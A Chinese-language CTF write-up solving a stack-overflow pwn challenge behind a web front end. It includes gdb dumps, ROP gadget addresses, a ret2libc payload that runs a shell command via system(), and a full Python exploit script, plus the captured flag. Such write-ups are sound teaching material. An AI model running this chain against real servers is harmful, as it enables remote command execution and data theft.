# SUSCTF@2026 289 Web — Writeup

> 赛事：SUSCTF@2026 正赛（game 9，`https://ctf.seusus.com`）· 队伍 Lucifer（team 239）· 解题时间 2026-10-17 10:4x–10:52
> 说明：本题由**并行会话**解出，本 WP 基于其原始记录（`exp/seusus-ctf/289/WP.md` + `raw/`）按本工作区 btfly 格式重构；前置分析（漏洞定位、主 buf 吃链空间、gadget 盘点）由主控会话完成。

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：289 Web / Pwn·Easy / 400
- **出题人**：longque
- **附件**：`attachments.zip` = `server`（ELF x86-64）+ `app/`（前端）+ `Dockerfile`（ubuntu:20.04）+ `nginx.conf` + `start.sh`
- **题面原文**（逐字）：

  > 不是哥们，这是 PWN 题？怎么我打开是个网页啊？放错题啦？
  > 出题人：longque

- **Flag 格式要求**：小写前缀 `susctf{...}`

## 关键事实（初始盘点）

| # | 动作 | 回显/观察 | 结论 |
|---|---|---|---|
| 1 | `curl /` | 一个登录页（用户名/密码，密码前端 `btoa`） | 前端是壳，`/api/` 反代到后端 |
| 2 | `nginx.conf` | `location / → localhost:8000`（python 静态 docroot `/app/app`）、`location /api/ → localhost:12580/`（**strip `/api/`**） | 打后端要走 `/api/...` |
| 3 | `file server` / checksec | ELF x86-64，**非 PIE / 无 canary / NX / Partial RELRO** | 有栈溢出预期 |
| 4 | IDA 反编译 | `main` 循环 `accept → read(fd,s,0x400) → sub_4024CD(s,buf) → write(fd,buf,strlen) → close`；`sub_4022E0`（POST /change）里 `memcpy(s[72] @ rbp-0x50, b64decode(new), len)` **无长度检查** | 栈溢出点 |
| 5 | 登录实测 | `POST /api/login username=admin&password=<b64>`；`密码 susctf1sAGoOdC7f`（base64 `c3VzY3RmMXNB…`）→ `status 400` 成功 | 前置条件可满足 |
| 6 | **gdb 断 0x4024cb（leave;ret）** | `rbp=0x7fffffffd070`、`s=0x7fffffffd020`、**`payload+0x90` 起是 `HTTP/1.1 200 OK…` 的 ASCII**（handler 返回前 `sprintf/strcat(a2=buf)` 就写在 main 的 `buf[1024]`） | **ret 之后只有 7 qword（56 B）可用** |
| 7 | gdb 寄存器 | `rdx=0x1d`（29 = strlen(json)）、`rax=buf`、`rsi=v6`、`r12=stack`、`r14=ld.so` | `write(fd, got, 29)` 的 rdx 是免费的 |
| 8 | `ropper server` | 有 `pop rdi; ret`(0x402973)、`pop rsi; pop r15; ret`(0x402971)、`mov rax,[rdi]; pop rdi; add rax,rdi; ret`(**0x4014ba**)、`call rax; ret`(**0x4014e3**) | 不需要 libc base 的 ret2libc 可行 |

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | 溢出 72+8 字节即可控 RIP | gdb 断点实测栈 | ❌ 证伪（`leave;ret` 后第 8 个 qword 起被响应 buf 的 ASCII 覆盖 ⇒ **只有 7 qword**） |
| 2 | ret2csu 能塞进链 | 数 qword | ❌ 证伪（ret2csu 要 15 qword > 7） |
| 3 | 直接 `write(4, write@got, 29)` 泄露 libc | 本地实测 | ⚠️ 半成立（能收到 29 B，但**首个请求时 write@got 还是 PLT 桩**；用 `read@got` 才稳） |
| 4 | 往 socket 写裸字节做 exfil | 远端实测 | ❌ 证伪（nginx 解析上游响应失败只回 502/501，玩家看不到裸字节） |
| 5 | 能回到 main 的 accept 循环续命 | 分析 `[rbp-4]/[rbp-8]` 写窗 | ❌ 证伪（fake frame 在 .bss 也不行：`[F-4]` 要在 `strcpy` 可写窗口内、`buf=F-0x830` 又要可写，两者差 0x830 > 窗口 624 B） |
| 6 | **`mov rax,[rdi]; add rax,rdi` + `call rax` 能做「不知道 libc base 的 ret2libc」** | 本地 WSL 同 chain 复现 | ✅ **证实**（只需 `system - read` 的固定 delta） |
| 7 | `strcpy(dest, s)` 是 .bss 写原语 | 读 handler 伪代码 + 实测 | ✅ **证实**（payload 前缀被抄到 0x405160，遇 NUL 停） |
| 8 | 用「写前端 docroot 再 GET」exfil | 远端 `GET /qq` | ✅ **证实**（200，43 B） |

## 实际步骤与命令

### 1. 程序结构与溢出点

```
nginx :9999 ── /     → python 前端 :8000（docroot=/app/app）
            └─ /api/ → server :12580（/api/change → /change）

start.sh: echo -n $GZCTF_FLAG > flag; unset GZCTF_FLAG; ./server & python ./app/server.py & nginx -g 'daemon off;'
```

`sub_4022E0`（POST /change）：

```c
char s[72];                       // rbp-0x50
v11 = b64decode(new, &src);       // 长度完全可控
memcpy(s, src, v11);              // ← 无长度检查栈溢出
strcpy(dest, s);                  // dest 是 .bss 0x405160 的全局口令 ⇒ 前缀写 .bss
```

前置：`strcmp(b64decode(old), dest) == 0`（`dest` 初值 `susctf1sAGoOdC7f`）。

### 2. 真难点：响应缓冲吃掉栈上 ROP 空间

handler 返回前会：

```c
sprintf(a2 /* = main 的 buf[1024] */, "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n…Content-Length: %d\r\n\r\n", strlen(json));
strcat(a2, json);   // 共 131 字节 ASCII 写进 buf
```

gdb（`gdb1.gdb`，断 0x4024cb）：

```
rbp=0x7fffffffd070   s=0x7fffffffd020
payload+0x50 = saved rbp    payload+0x58 = ret
payload+0x90 = main.buf  ← 已被 HTTP/1.1 … 覆盖
regs: rax=buf  rsi=v6  rdx=0x1d(29)  r12=stack  r14=ld.so
```

⇒ **ret 起只有 7 个 qword**（payload 0x58–0x8f）。ret2csu 塞不下。

### 3. 7 qword 内的 ret2libc（本题钥匙）

| 地址 | gadget | 用途 |
|---|---|---|
| 0x402973 | `pop rdi; ret` | arg1 |
| 0x402971 | `pop rsi; pop r15; ret` | arg2 |
| **0x4014ba** | **`mov rax,[rdi]; pop rdi; add rax,rdi; ret`** | 从 GOT 取 libc 指针 + 加常量偏移 |
| **0x4014e3** | **`call rax; ret`** | 调任意算出来的地址 |

只要知道目标函数与某个已解析 GOT 符号之间的**固定偏移差**（同一 libc 版本内是常量），
就能在 7 qword 里把 `system` 调起来。

### 4. 命令串：`strcpy(dest, s)` 写 .bss

payload 前 80 字节放命令串（NUL 结尾），它同时出现在栈上和 `.bss 0x405160`；
偏移 0x50 的 saved rbp 随便填；0x58 起放 7 qword 链，最后 `call rax` → `system(0x405160)`。

命令：`cp /app/flag /app/app/qq`（22 B；`/app/app` 是 python 前端 docroot）。

**exfil 绕开 nginx 的 HTTP 解析**：不往 socket 写裸字节（nginx 只会 502），把 flag 落到前端
能静态服务的目录，再 `GET /qq` 取回。

### 5. 最终 payload（144 B）

```
offset 0x00 : "cp /app/flag /app/app/qq\0" + 'A' 填充到 0x50
offset 0x50 : 0x4242424242424242                 (saved rbp 垃圾)
offset 0x58 : 0x0000000000402973  pop rdi ; ret
offset 0x60 : 0x0000000000405078  &read@got
offset 0x68 : 0x00000000004014ba  mov rax,[rdi]; pop rdi; add rax,rdi; ret
offset 0x70 : 0xfffffffffff440b0  delta = system - read = -0xbbf50
offset 0x78 : 0x0000000000402973  pop rdi ; ret
offset 0x80 : 0x0000000000405160  &cmd (0x405160)
offset 0x88 : 0x00000000004014e3  call rax ; ret
```

执行：`rdi=&read@got` → `rax=read@libc` → `pop rdi=delta` → `rax=read+delta=system`
→ `pop rdi=0x405160` → `call rax` → `system("cp /app/flag /app/app/qq")`。
system 返回后 `ret` 掉进被覆盖的 buf → 进程崩，但命令已执行（前端/nginx 不受影响）。

### 6. 为什么选 `read@got`

- `strcpy/strlen/memcpy/memset/strcat/strcmp/strchr/strstr/strncpy` 在 glibc 里都是 **IFUNC**，
  GOT 存的是按 CPU 特性挑的实现（`__strcpy_avx2` 等），偏移随宿主 CPU 变；`read` 是普通
  syscall wrapper（focal `read@@GLIBC_2.2.5` = FUNC），稳定。
- `read` 在本请求里**必然已解析**：main 进 handler 前就 `call read@plt`(0x402865) 过。
  （`write` 在 handler 返回前还没被调过，首请求用 `write@got` 会读到 PLT 桩。）

### 7. libc 版本与 delta

Dockerfile `FROM ubuntu:20.04` + `apt-get dist-upgrade`，容器内 `nginx/1.18.0 (Ubuntu)`；
focal-updates/security 仓库当前只剩一个版本：

```
libc6_2.31-0ubuntu9.18_amd64.deb
  system = 0x52290      read = 0x10e1e0      delta = system - read = -0xbbf50 (-769872)
```

## 证据与产物路径

| 文件 | 说明 |
|---|---|
| `exp/seusus-ctf/289/raw/flag_response.bin` | **flag 原始 HTTP 响应**（43 B = 42 B flag + `\n`） |
| `exp/seusus-ctf/289/raw/flag_response_headers.txt` | 响应头（`GET /qq` 200） |
| `exp/seusus-ctf/289/raw/flagcheck_output.txt` | `flagcheck_runner.py` 逐字/长度/hex 核验输出 |
| `exp/seusus-ctf/289/raw/payload.bin` / `request.bin` | 命中那发的完整 payload 与请求 |
| `exp/seusus-ctf/289/raw/remote_exploit_resp.bin` | 命中时 nginx 回的 502（后端按预期崩） |
| `exp/seusus-ctf/289/gdb1.gdb` / `gdb_epilogue.txt` | 断点 0x4024cb 的寄存器/栈转储（7 qword 结论依据） |
| `exp/seusus-ctf/289/{exp.py,lh.py,gadgets.py,libcoff.py,env.py,w.sh}` | 利用脚本与本地实验室 |
| `exp/seusus-ctf/chal9/289/{exp1.py,l289.py,gadgets.py,att/server.ida/}` | 主控会话的前置分析（漏洞定位/伪代码/gadget 盘点） |
| 台账：`flag-ledger.md`（289 行） | |

## 有效路线

`认出前端是壳、后端是手写 C socket 服务 → 定位 /api/change 的 memcpy 栈溢出 + admin 口令 → gdb 发现 ret 后只有 7 qword（main buf 被 sprintf 覆盖）→ 用 mov rax,[rdi];add rax,rdi + call rax 做 delta ret2libc → strcpy(dest,s) 把命令串写进 .bss → system("cp /app/flag /app/app/qq") → GET /qq 取旗`

## 失败与调整

- **当成 Web 题**：其实 `/api/login`、`/api/change` 是手写 C 服务路由，前端只是壳。
- **以为链可以很长**：被 handler 返回前的 `sprintf/strcat(a2=buf)` 把 payload 0x90 起写成 ASCII
  ⇒ gdb 断 0x4024cb 才看清，**7 qword 是硬约束**。
- **往 socket 写裸 libc 字节做 leak**：nginx 解析上游响应失败只回 502/501，玩家看不到。
  ⇒ 调整：换 exfil 通道 = 「写前端 docroot 再 GET」。
- **想回 main accept 循环续命**：fake frame 需要 `[F-4]` 在 strcpy 窗口内且 `buf=F-0x830` 可写，
  两者差 0x830 > 窗口 624 B ⇒ 不可行。
- **首请求用 `write@got`**：读到的是 PLT 桩。⇒ 改用 `read@got`（main 里已解析）。
- **本地多实例**：`server` 硬编码 listen 12580 且无 SO_REUSEADDR，改 0x2779 处 2 字节 imm 换端口。
- **`argparse` 负数**：`--delta -0xbbf50` 被当选项，用 `--delta=-0xbbf50`。
- **隧道路径**：必须写 `/api/change`（nginx strip 前缀），直接 `/change` 落到 python 前端 → 501。

## 结果及验证方法

- **结果**：`susctf{W3b_pwn-I5_@_ComMON_g4Me53295fa7a3}`（42 字节）
- **hex**：`7375736374667b5733625f70776e2d49355f405f436f6d4d4f4e5f67344d65353332393566613761337d`
- **出处**：容器内 `/app/flag`（`start.sh` 写入的 `$GZCTF_FLAG`）经 RCE 复制到前端 docroot
  `/app/app/qq`，再由 `GET /qq` 取回（HTTP 200，43 B = 42 B + 尾 `\n`）。
- **验证**：
  1. 真实远端响应逐字核验（`raw/flag_response.bin`）；
  2. `flagcheck_runner.py --blob raw/flag_response.bin` 三段核验全过（纯 ASCII/无空白/逐字出现）；
  3. 本地 WSL 同 chain 用本地 libc 的 delta 先复现（`cp /etc/hostname /tmp/qq289` 成功）；
  4. 长度 42 + hex 与响应字节一致。
- 已按题面要求以小写前缀提交（平台 accepted）。

## exp

```python
#!/usr/bin/env python3
"""289 Web —— delta ret2libc（7 qword 链）打 /api/change，读前端 docroot 取旗。
用法: python exp.py --base http://127.0.0.1:18101 --delta=-0xbbf50 --cmd "cp /app/flag /app/app/qq"
"""
import argparse, base64, struct, urllib.parse, urllib.request

POP_RDI      = 0x402973
MOV_RAX_RDI  = 0x4014ba     # mov rax,[rdi]; pop rdi; add rax,rdi; ret
CALL_RAX     = 0x4014e3     # call rax; ret
READ_GOT     = 0x405078
DEST         = 0x405160     # 全局口令缓冲（strcpy(dest,s) 的落点）
OLD          = b"susctf1sAGoOdC7f"

def p64(x): return struct.pack("<Q", x & 0xffffffffffffffff)

def build(cmd: bytes, delta: int) -> bytes:
    assert len(cmd) < 0x50
    payload  = cmd + b"\x00" + b"A" * (0x50 - len(cmd) - 1)   # 命令串在 .bss 0x405160
    payload += p64(0x4242424242424242)                        # saved rbp
    payload += p64(POP_RDI) + p64(READ_GOT)
    payload += p64(MOV_RAX_RDI) + p64(delta)
    payload += p64(POP_RDI) + p64(DEST)
    payload += p64(CALL_RAX)                                  # system(cmd)
    return payload

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:18101")
    ap.add_argument("--delta", required=True)
    ap.add_argument("--cmd", default="cp /app/flag /app/app/qq")
    ap.add_argument("--out", default="/qq")
    a = ap.parse_args()
    delta = int(a.delta, 0)

    payload = build(a.cmd.encode(), delta)
    body = "old=" + base64.b64encode(OLD).decode() + "&new=" + base64.b64encode(payload).decode()
    req = urllib.request.Request(a.base + "/api/change", data=body.encode(),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        urllib.request.urlopen(req, timeout=20).read()      # 预期 502（后端崩）
    except Exception as e:
        print("[*] backend died as expected:", e)
    print(urllib.request.urlopen(a.base + a.out, timeout=10).read().decode())
    # susctf{W3b_pwn-I5_@_ComMON_g4Me53295fa7a3}

if __name__ == "__main__":
    main()
```

## 复盘 checklist

- [x] 题面逐字、附件结构与 checksec 记录
- [x] 关键假设都有判定实验与结论（✅/❌/⚠️）
- [x] flag 逐字来自真实 HTTP 响应，长度/hex 交叉核对
- [x] 本地复现 + 远端一击两条独立证据
- [x] 证据文件路径齐全（原始响应、payload、gdb 转储）
- [x] 手法已沉淀 `kb\own\手法库.md`（7 qword 极限链 / delta ret2libc / strcpy(dest,s) 写 .bss / docroot exfil）
- [x] 死路已沉淀 `kb\own\死路库.md`（裸字节 exfil、回 accept 循环、write@got 首请求、ret2csu 空间不足）
